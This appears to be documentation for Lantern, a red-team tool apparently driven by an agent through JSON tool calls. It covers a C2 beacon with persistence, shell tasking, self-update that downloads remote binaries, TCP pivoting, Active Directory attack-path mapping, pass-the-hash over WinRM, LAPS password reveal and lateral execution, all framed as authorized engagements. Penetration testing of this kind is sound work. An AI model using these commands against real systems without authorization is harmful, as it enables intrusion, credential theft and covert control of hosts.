# Persistence

Post-exploitation in Lantern is a **beacon**: an authorized-deployment
collection agent that checks in to your Lantern collector with host
inventory, receives queued commands, and can relay traffic into the target's
internal network. Everything about it is built for a written, auditable
engagement: quiet by default, self-identifying, removable with one command.

> `beacon_deploy` performs an active deployment — it requires the
> operator's written engagement reference **and** `--offensive`. The
> read-only companions (`beacon_ingest`, `beacon_status`, `beacon_jobs`)
> do not demand the flag; only deployment is an attack action.

## The pieces

| Tool | Role | Gate |
|---|---|---|
| `beacon_deploy` | generate and stage a Linux beacon for an in-scope endpoint | `authorization` + `--offensive` |
| `win_beacon_deploy` | the same for a Windows endpoint (PowerShell agent) | `authorization` + `--offensive` |
| `beacon_ingest` | parse one check-in body into the campaign record | read-only |
| `beacon_status` | the live fleet view: hosts, check-in age, snapshot fields | read-only |
| `beacon_jobs` | the command channel: queue jobs, review results | operator-run |
| `beacon_pivot` | internal recon and TCP relay through a beacon host | operator-run |
| `win_beacon_cred_surface` | summarize a Windows inventory's credential surface (presence only) | read-only |

## `beacon_deploy`

```json
{
  "tool": "beacon_deploy",
  "input": {
    "authorization": "ERO-2026-118, operator approval in-session",
    "collector_url": "http://collector.lantern.local:7800",
    "host_label": "finbank-exch1",
    "interval_min": 15
  }
}
```

What it returns is a **self-contained POSIX script**. It records host
inventory — identity, network peers, listening ports, active users,
persistence state, resource state — and posts it to your collector's
`/ingest` endpoint with an auth token.

| Parameter | Default | Meaning |
|---|---|---|
| `authorization` | required | engagement reference, stored on every artifact |
| `collector_url` | required | this Lantern's collector, e.g. `http://collector.lantern.local:7800` |
| `token` | generated | shared auth token, `lntn-`-prefixed |
| `interval_min` | `15` | check-in interval — **keep it high: quiet by design** |
| `host_label` | none | your operator label for the endpoint |

The token is generated when omitted and shown once; every check-in carries
it in the `X-LNTN-Auth` header, with the host id in `X-LNTN-Host`.

### The compiled beacon

For deployed use, build the dedicated binary:

```sh
cargo build -p lantern-beacon --release
```

`target/release/lantern-beacon` is a small, standalone binary (a few hundred
KB, no dependencies beyond libc — the crate is std-only) with four modes:

```sh
lantern-beacon version      # version line
lantern-beacon loop         # one check-in cycle
lantern-beacon --loop       # check in forever, sleeping LNTN_INTERVAL between cycles
lantern-beacon install      # persistence via systemd-user + cron fallback
lantern-beacon uninstall    # service disabled, unit and binary removed
```

It is configured entirely by environment:

| Variable | Meaning |
|---|---|
| `LNTN_COLLECTOR` | collector URL, e.g. `http://collector.lantern.local:7800` |
| `LNTN_TOKEN` | the shared auth token |
| `LNTN_INTERVAL` | check-in interval in seconds, default `900` |

The beacon identifies itself in its systemd service description, spools
results locally between check-ins (so a failed check-in never loses data),
and uninstall mode removes the unit and itself. It reports honestly: agent
version, hostname, user, kernel, architecture, uptime.

> The compiled beacon speaks plain HTTP only — an `https://` collector is
> refused at check-in time rather than failing silently. Terminate TLS on a
> local reverse proxy if the collector must be reached across networks.

Each cycle posts the inventory plus everything spooled since the last
acknowledged check-in, then executes up to **ten jobs** from the response.
A real check-in looks like this (the collector side of the wire is plain
text — you can debug it with nothing but netcat):

```
auth=lntn-docs-demo
host=620c113d0ee5432489c893176a6267e5

v agent=lantern-beacon/0.8.2
v hostname=ghost
v user=ianclemence
v kernel=6.18.65+rpt-rpi-2712
v arch=aarch64
v uptime=up 3129 seconds
v listen=22
v listen=5900
...
```

### Job verbs

The compiled beacon recognizes named verbs before falling back to the
shell. Every verb answers on the `result:<hexid>:<output>` wire, so the
collector files them all the same way:

| Verb | Arguments | What runs on the beacon host |
|---|---|---|
| `pull` | `<absolute-path>` | base64-chunks one regular file (64 KiB chunks, 2 MiB cap) into `result:...:file <path> <i>/<n> <b64>` lines |
| `push` | `<absolute-path> <base64>` | decodes and writes the file, creating parent directories; answers `pushed <path> <bytes>` |
| `ps` | — | first 80 PIDs from `/proc` as `<pid> <comm> <state>` |
| `services` | — | systemd unit files, enabled `.wants` links, and `/etc/init.d` scripts |
| `screenshot` | — | full-screen capture via `import`, `scrot`, or `grim` (needs `DISPLAY` or `WAYLAND_DISPLAY`); answers honestly when headless |
| `tunnel` | `<id> <listen_port> <host:port>` | raw TCP forwarder bound on `0.0.0.0:<listen_port>`; at most 8 concurrent tunnels |
| `tunnel-stop` | `<id>` | removes the tunnel; its listener stops accepting within ~50 ms |
| `tunnels` | — | lists every tunnel in the persistent registry |
| `update` | `<url> <sha256>` | self-update — see below |
| anything else | — | shell fallback: `sh -c` the command, output sanitized to one 8 KB line |

Limits the beacon enforces on every job: hex-only ids, shell commands up to
256 KB from the wire, results flattened to single lines and capped at 8 KB.
The built-in verbs are all bounded reads or bounded listeners; the shell
fallback runs without its own wall-clock cap, so keep queued commands
self-bounding (the queue validates 256 characters, but `yes` is a valid
command).

Job results are spooled in `~/.local/share/lantern-beacon/results.spool`
and delivered on the **next** check-in; the collector's `ok`
acknowledgement clears what it received and keeps what it has not seen
yet. Tunnels are registered in `tunnels.reg` in the same directory, so the
list survives a beacon restart.

### Self-update

```sh
# on the collector side: stage a new binary and compute its digest
sha256sum lantern-beacon-x86_64-unknown-linux-gnu
```

Then queue the update job — URL first, expected SHA-256 second:

```
update http://collector.lantern.local:7800/bin/lantern-beacon 0b366c31c5b43ecc0a26595a1aa9f48172e1989cf28324d156252bdbb22facae
```

The beacon downloads over plain HTTP (10 MiB cap), hashes what it
received, and refuses to swap on any mismatch (`update-error sha-mismatch
got=...`). On a matching digest it writes the new binary next to the
running one, makes it executable, renames it over the old file, spawns a
fresh `loop` process, and exits — systemd's `Restart=on-failure` or the
cron entry picks up the new binary with no operator visit.

Windows cannot rename a running executable. There the update stages
`lantern-beacon.exe.new` and writes a `<exe>.pending` marker instead; the
next time the beacon starts, it applies the pending swap before its first
check-in. Same digest gate, one-cycle delay.

### The cross-compile matrix

Signed release artifacts are staged in `crates/lantern-beacon/dist/`:

| Artifact | Target | Form |
|---|---|---|
| `lantern-beacon-x86_64-unknown-linux-gnu` | x86_64 Linux | ELF, dynamically linked against libc |
| `lantern-beacon-aarch64-unknown-linux-gnu` | aarch64 Linux (the fleet target) | ELF, dynamically linked against libc |
| `lantern-beacon-x86_64-pc-windows-gnu.exe` | x86_64 Windows | PE32+ console executable |
| `SHA256SUMS` | all of the above | one sha256 per artifact, the digest a self-update job must quote |

Verify a staged matrix before deploying any of it:

```sh
sha256sum -c crates/lantern-beacon/dist/SHA256SUMS
```

All three artifacts weigh in around half a megabyte — the whole agent is
one std-only binary you can `scp` and run.

## The collector

The collector is not a separate service you install — it is built into
`lantern daemon`. Start the daemon and it opens the beacon endpoint:

```sh
lantern daemon
```

```
lantern daemon: polling /home/ianclemence/.local/share/lantern/lantern.db every 30s
lantern collector: beacon endpoint on http://0.0.0.0:7800/ingest
```

| Variable | Meaning |
|---|---|
| `LANTERN_C2_PORT` | fixed collector port; default is an ephemeral free port |
| `LANTERN_C2_TOKEN` | when set, check-ins must carry this exact token (strict mode) |

The collector validates its boundary before anything is stored: host_id
charset plus a traversal check, the `lntn-` auth format, an optional strict
shared token, a file cap, and a loud bind failure — if the port is taken,
it tells you beacons will fail rather than failing silently. Check-ins are
parsed by the same code as `beacon_ingest` and filed as host records in
SQLite (`beacon_checkins`, persistent since schema v9 — a crash or a second
Lantern instance cannot lose or fork the record).

## The command channel

`beacon_jobs` is the operator's channel to deployed hosts. **Queue** a
shell command for a beacon host; it executes on the beacon's next check-in
(60-second timeout and 8 KB output cap on the shell beacon; the compiled
beacon caps output at 8 KB too), and the result comes back on the check-in
after that. **List** reviews the pipeline: pending jobs, sent jobs, and
reported results.

```json
{"tool": "beacon_jobs", "input": {"action": "queue", "host": "finbank-exch1", "command": "id; ss -tlnp", "authorization": "ERO-2026-118, operator approval in-session"}}
{"tool": "beacon_jobs", "input": {"action": "list", "host": "finbank-exch1"}}
```

Queueing demands the engagement reference — tasking a deployed agent is an
attack action. Job ids are hex-validated, commands are capped at 256
characters, and at most ten jobs run per check-in. The wire contract is
plain text by design — `job:<hexid>:<command>` out, `result:<hexid>:<output>`
back — so you can debug it with nothing but netcat.

Mechanically it is a file pipeline, which is why it survives crashes:
queueing writes `beacon_jobs/<host>/pending/<id>_<name>.cmd`; the
collector serves pending files on the host's next check-in, moves them to
`sent/`, and stores every `result:` line the beacon reports as
`beacon_jobs/<host>/results/<id>.txt`. `action=list` reads those same
directories back to you.

## Internal recon and TCP relay

`beacon_pivot` turns a compromised (engagement-authorized) beacon host into
your path into the internal segment.

**Internal recon** queues an internal-scan job the beacon executes from its
own vantage:

```json
{"tool": "beacon_pivot", "input": {"action": "internal-scan", "host": "finbank-exch1", "cidr": "10.20.0.0/24"}}
```

**TCP relay** opens a listener on the beacon's loopback that forwards every
byte to one internal service — point client tools at that loopback port
*from the beacon host* to reach an internal web UI, SMB, RDP, or MSSQL:

```json
{"tool": "beacon_pivot", "input": {"action": "relay", "host": "finbank-exch1", "target_host": "10.20.0.15", "target_port": 3389, "listen_port": 13389}}
```

v1 relays exactly one service per job and holds no session state; a full
SOCKS proxy over the beacon is the planned next step. The relay validates
its ports (1–65535, numeric) at both ends.

Relays are **idempotent**: the beacon script keeps a pid file per listen
port (`relay.<port>.pid`) and refuses to stack a second forwarder on a
port that already has one, so re-queueing the same relay job converges
instead of forking listeners. Uninstall cleans up after itself — every
live relay is killed from its pid file before the service, state
directory, and cron entry are removed.

The compiled beacon ships its own tunnel verbs (`tunnel`, `tunnel-stop`,
`tunnels`) with the same one-service-per-tunnel semantics, implemented
in-process rather than through `nc` fifos: at most eight concurrent
tunnels, bound on `0.0.0.0`, each registered in `tunnels.reg` so the list
survives a restart. Queue them as ordinary jobs:

```
job:<hexid>:tunnel rdp1 13389 10.20.0.15:3389
```

## The Windows beacon

`win_beacon_deploy` stages the Windows equivalent: a self-contained
PowerShell script that records identity, OS build, domain role, AV product,
local-admin group members, network adapters, listening ports, established
peers, running services, scheduled-task names, recent 4624 logons, and
**credential-store presence** — cmdkey entry count, DPAPI blob count,
browser Login Data files.

`win_beacon_cred_surface` then reads one inventory payload and summarizes
the credential surface: which stores exist, domain role, local admin
exposure, wifi profile count, logon cadence.

The staged artifact is a `.ps1` with two exact commands, both returned by
the deploy call:

```sh
powershell -ExecutionPolicy Bypass -File win_beacon_<ts>.ps1 -Install     # persists as the LNTNBeacon logon scheduled task
powershell -ExecutionPolicy Bypass -File win_beacon_<ts>.ps1 -Uninstall   # deletes the task, the state dir, and the script itself
```

The script self-identifies in its scheduled-task description and refuses
nothing at uninstall time — one command removes everything it created.

Presence only, deliberately: the analyzer **counts and classifies, it never
emits credential material**. cmdkey entries are counted, DPAPI blobs are
counted, browser Login Data files are sized — no store is ever opened.
What you do about an exposed DPAPI store is an operator decision with its
own authorization, not a default pipeline step. The tool's own doctrine
line: *"presence not values: the beacon reports that stores exist, never
their contents."*

## The AD graph, in full

When the internal picture is built, `ad_graph` connects to a Domain
Controller over LDAP (389, or 636 for LDAPS; anonymous or simple bind) and
builds a directed graph — users, groups, computers, domain trusts — from
paged searches, capped at 5,000 objects by default (hard maximum 20,000).
It flags, from pure LDAP attributes: Kerberoastable accounts (SPN set,
enabled), AS-REP-roastable accounts (`DONT_REQ_PREAUTH`), unconstrained
delegation (`TRUSTED_FOR_DELEGATION`), and privileged accounts
(`adminCount=1`, or membership in the well-known privileged groups).

The tool is read-only authenticated recon — no credential extraction, no
directory writes — but it is still active directory access, so it sits
behind the offensive gate.

One tool, nine actions:

| Action | What it reports |
|---|---|
| `enum` (default) | the graph: node and edge counts, all flags, trust evidence |
| `paths` | **all** simple attack paths from enabled users to privileged groups |
| `kerberoastable` | the Kerberoastable account names |
| `asrep` | the AS-REP-roastable account names |
| `session` | users active in the last 14 days (see the honest note below) |
| `local-admins` | `net localgroup Administrators` per computer, over WinRM |
| `laps` | which computers have LAPS, which the bind can read |
| `gpo` | GPOs plus the OU-to-GPO map with inheritance |
| `export-bloodhound` | the graph as a BloodHound-compatible JSON artifact |

### All paths, ranked by cost

`action=paths` does not stop at the shortest route. It enumerates every
simple path from each enabled user to every privileged group, up to depth
6, then ranks them by **cost: hops plus one for every privileged node the
path crosses**. A path through Domain Admins costs more than the same
length through a plain helpdesk group — so the cheapest route to a target
is the one that needs the fewest privileges already in hand. The top 10
paths per target come back, each as a named chain:

```json
{
  "target": "SQL Admins",
  "user": "eve",
  "length": 2,
  "cost": 3,
  "chain": [
    {"kind": "user", "name": "eve"},
    {"kind": "group", "name": "Helpdesk"},
    {"kind": "group", "name": "SQL Admins"}
  ]
}
```

The enumeration is bounded on purpose: at most 500 starting users, at most
1,000 paths per start, depth 6. Graphs beyond that need a narrower `domain`
or a higher `max_objects`, not an unbounded walk.

### `local-admins`: the WinRM composition

`action=local-admins` derives the `AdminTo` edges LDAP cannot show. For up
to 20 computers (pass `computers`, or let it resolve every graph computer's
`dNSHostName`), it runs `net localgroup Administrators` through the same
WinRM transport `lateral_exec` uses — port 5985 by default, 5986 with
`winrm_https`, 300 ms spacing between hosts, 75-second timeout each, and a
full in-process NTLMv2 handshake. Authenticate with `winrm_user` plus
exactly one of `winrm_password` or `winrm_nthash` — a 32-hex NT hash works,
so **pass-the-hash is supported without ever holding the password**:

```json
{
  "tool": "ad_graph",
  "input": {
    "host": "dc01.corp.local",
    "action": "local-admins",
    "authorization": "ERO-2026-118, operator approval in-session",
    "winrm_user": "CORP\\jdoe",
    "winrm_nthash": "31d6cfe0d16ae931b73c59d7e0c089c0",
    "computers": ["sql01", "finbank-exch1"]
  }
}
```

Each member that matches a graph user or group gains an `AdminTo` edge to
that computer — the merged graph feeds both `paths` and the BloodHound
export.

### `laps`: presence first, values on request

LAPS reporting works the same way the Windows beacon does — presence
before contents. The default run reports, per computer: which LAPS
generation is in place (`ms-MCS-AdmPwd` is v1, `ms-LAPS-Password` is v2),
whether the bind account can read it, and **no password**. Add
`reveal: true` and the readable values are included — a deliberate
operator step, because a revealed LAPS password is a local-admin credential
for every machine in scope:

```json
{"tool": "ad_graph", "input": {"host": "dc01.corp.local", "action": "laps"}}
```

```
... 3 computer(s) with LAPS, 2 readable by bind; pass reveal:true for values
```

### `export-bloodhound`: the graph, out

`action=export-bloodhound` writes the graph as `ad_graph_bloodhound.json`
in the flow's artifacts — users, groups, computers, and domains with the
BloodHound ingester's node shape (`Properties`, `MemberOf`, `AdminTo`,
`Sessions`, `HasSIDHistory`), `meta.version: 3`. Pass the rows from
`action=local-admins` as `local_admins` and group memberships are expanded
so every enabled user under an admin group gains its `AdminTo` edges — the
paths BloodHound draws are the paths this graph already contains:

```json
{"tool": "ad_graph", "input": {"host": "dc01.corp.local", "action": "export-bloodhound", "local_admins": [{"computer": "SQL01", "members": ["CORP\\bob", "CORP\\IT Staff"]}]}}
```

Open the artifact in BloodHound, or read it directly — it is plain JSON
with every flag the enum recorded.

### The session honesty note

`action=session` reports users authenticated in the last 14 days from
`lastLogonTimestamp`. It does **not** report session edges, and the payload
says so: Active Directory does not expose logon sessions over LDAP; real
user→computer session edges need RPC/SMB collection. Recency, not a
fabricated graph.

## Lateral movement, in one hop

The graph names the route; `lateral_exec` walks the last hop of an
`ad_graph` chain — it executes **one command** on one internal host using a
credential already discovered in the flow. Transports are WinRM over 5985/
5986 with a full in-process NTLMv2 handshake (pass-the-hash included), or
SSH.

One command, one host, one credential from the graph, fully audited. That
is the intended shape of lateral work in Lantern: a deliberate operator
step, not an autonomous sweep.

## teardown

End every engagement by removing what you deployed:

```sh
lantern-beacon uninstall      # on the target: disables the service, removes unit + binary
```

and confirm the collector's fleet view is clean:

```json
{"tool": "beacon_status", "input": {}}
```
